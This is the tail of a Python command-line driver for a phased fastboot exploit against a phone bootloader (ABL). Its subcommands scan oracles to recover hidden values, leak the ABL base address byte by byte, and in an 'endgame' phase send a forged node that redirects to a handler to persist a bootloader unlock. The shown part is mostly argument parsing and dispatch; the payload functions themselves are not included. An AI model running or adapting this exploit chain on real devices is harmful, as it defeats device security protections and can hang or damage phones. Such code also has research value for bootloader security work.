        tag, payload = fb.send_command(cmd)
    except Exception as e:
        log("cmd EXC %s: %s" % (type(e).__name__, e))
        return 2
    log("cmd reply -> %r %r" % (tag, payload))
    return 0 if tag in (b"OKAY", b"DATA") else 1


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------
def build_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(description="juniper fastboot live-test driver (phases 0-3)")
    ap.add_argument("--pid", type=lambda x: int(x, 0), default=FASTBOOT_PID,
                    help="fastboot PID (default 0xd00d; 0x4ee7 is the Android adb-only PID)")
    ap.add_argument("--timeout-ms", type=int, default=5000)
    ap.add_argument("--log", default=None, help="append a timestamped log to this file")
    sub = ap.add_subparsers(dest="what", required=True)

    sub.add_parser("hostcheck", help="Windows registry check of the driver bound to 18d1:d00d")
    sub.add_parser("list", help="list video devices (fastboot_rawusb.list())")

    p = sub.add_parser("preflight", help="Phase 0: getvar all/unlocked, oem device-info, oem get_bk_log")
    p.add_argument("--out-dir", default=str(Path(__file__).resolve().parents[2] / "agents_out" / "fastboot_live"))

    p = sub.add_parser("phase1", help="Phase 1: harmless 0x100010 shot with getvar:max-download-size")
    p.add_argument("-v", "--verbose", action="store_true")

    p = sub.add_parser("oracle-a", help="Phase 2: scan C for O24")
    p.add_argument("--start-i", type=lambda x: int(x, 0), default=0)
    p.add_argument("--cap", type=lambda x: int(x, 0), default=ORACLE_A_CAP)
    p.add_argument("--no-arm-first", action="store_true",
                   help="do not send getvar:max-download-size before the first shot")
    p.add_argument("--chunk", type=lambda x: int(x, 0), default=0x10000)
    p.add_argument("-v", "--verbose", action="store_true")

    p = sub.add_parser("oracle-b", help="Phase 3: scan Xg lattice for X")
    p.add_argument("--o24", type=lambda x: int(x, 0), required=True)
    p.add_argument("--world", choices=["low", "high", "both"], default="both")
    p.add_argument("--start-k", type=lambda x: int(x, 0), default=0)
    p.add_argument("--max-k", type=lambda x: int(x, 0), default=ORACLE_B_MAX_K)
    p.add_argument("--arm-first", action="store_true",
                   help="send getvar:max-download-size first (ONLY if the phone was reset; "
                        "after Oracle A the ABL var list is dead and a getvar would crash)")
    p.add_argument("--no-confirm", action="store_true")
    p.add_argument("--chunk", type=lambda x: int(x, 0), default=0x10000)
    p.add_argument("-v", "--verbose", action="store_true")

    p = sub.add_parser("oracle-c", help="Phase 4: leak B_ABL byte-wise (needs O24 and X)")
    p.add_argument("--o24", type=lambda x: int(x, 0), required=True)
    p.add_argument("--x", type=lambda x: int(x, 0), required=True)
    p.add_argument("--known", default="",
                   help="confirmed prefix bytes as hex (resume), e.g. 20f9")
    p.add_argument("--start-v", type=lambda x: int(x, 0), default=None,
                   help="start the next byte scan at this candidate value")
    p.add_argument("--wide-b0", action="store_true",
                   help="scan byte0 over all 256 values if the fixed 0x20 does not hit")
    p.add_argument("--no-confirm-upper", action="store_true")
    p.add_argument("--chunk", type=lambda x: int(x, 0), default=0x10000)
    p.add_argument("-v", "--verbose", action="store_true")

    p = sub.add_parser("endgame", help="Phase 5: forged node -> handler B_ABL+0x22A84 "
                                       "(persists unlock; phone hangs - power cycle after)")
    p.add_argument("--o24", type=lambda x: int(x, 0), required=True)
    p.add_argument("--x", type=lambda x: int(x, 0), required=True)
    p.add_argument("--b-abl", type=lambda x: int(x, 0), required=True)
    p.add_argument("--save", default=None, help="also write the built payload to this file")
    p.add_argument("--chunk", type=lambda x: int(x, 0), default=0x10000)
    p.add_argument("-v", "--verbose", action="store_true")

    p = sub.add_parser("cmd", help="send a plain fastboot command (fixed VID:PID)")
    p.add_argument("command")
    return ap


def main(argv: list[str] | None = None) -> int:
    ap = build_parser()
    a = ap.parse_args(argv)
    if a.what == "hostcheck":
        return hostcheck()
    log = make_logger(a.log)
    try:
        if a.what == "list":
            fr.FASTBOOT_VID = FASTBOOT_VID
            fr.FASTBOOT_PID = a.pid
            fr.list_devices()
            return 0
        fb = open_device(a.pid, a.timeout_ms, log)
        try:
            if a.what == "preflight":
                return run_preflight(fb, Path(a.out_dir), log)
            if a.what == "phase1":
                return run_phase1(fb, log, verbose=a.verbose)
            if a.what == "oracle-a":
                return run_oracle_a(fb, log, start_i=a.start_i, cap=a.cap,
                                    arm_first=not a.no_arm_first, chunk=a.chunk,
                                    verbose=a.verbose)
            if a.what == "oracle-b":
                return run_oracle_b(fb, log, o24=a.o24, world=a.world,
                                    start_k=a.start_k, max_k=a.max_k,
                                    arm_first=a.arm_first, confirm=not a.no_confirm,
                                    chunk=a.chunk, verbose=a.verbose)
            if a.what == "oracle-c":
                try:
                    known = bytes.fromhex(a.known) if a.known else b""
                except ValueError:
                    log("oracle-c: --known must be hex (e.g. 20f9)")
                    return 2
                return run_oracle_c(fb, log, o24=a.o24, x=a.x, known=known,
                                    start_v=a.start_v, wide_b0=a.wide_b0,
                                    confirm_upper=not a.no_confirm_upper,
                                    chunk=a.chunk, verbose=a.verbose)
            if a.what == "endgame":
                return run_endgame(fb, log, o24=a.o24, x=a.x, b_abl=a.b_abl,
                                   chunk=a.chunk, verbose=a.verbose, save_path=a.save)
            if a.what == "cmd":
                return run_cmd(fb, a.command, log)
        finally:
            close_device(fb)
    except SystemExit as e:
        print("exit: %s" % (e,), file=sys.stderr)
        return 2
    return 2


if __name__ == "__main__":
    raise SystemExit(main())
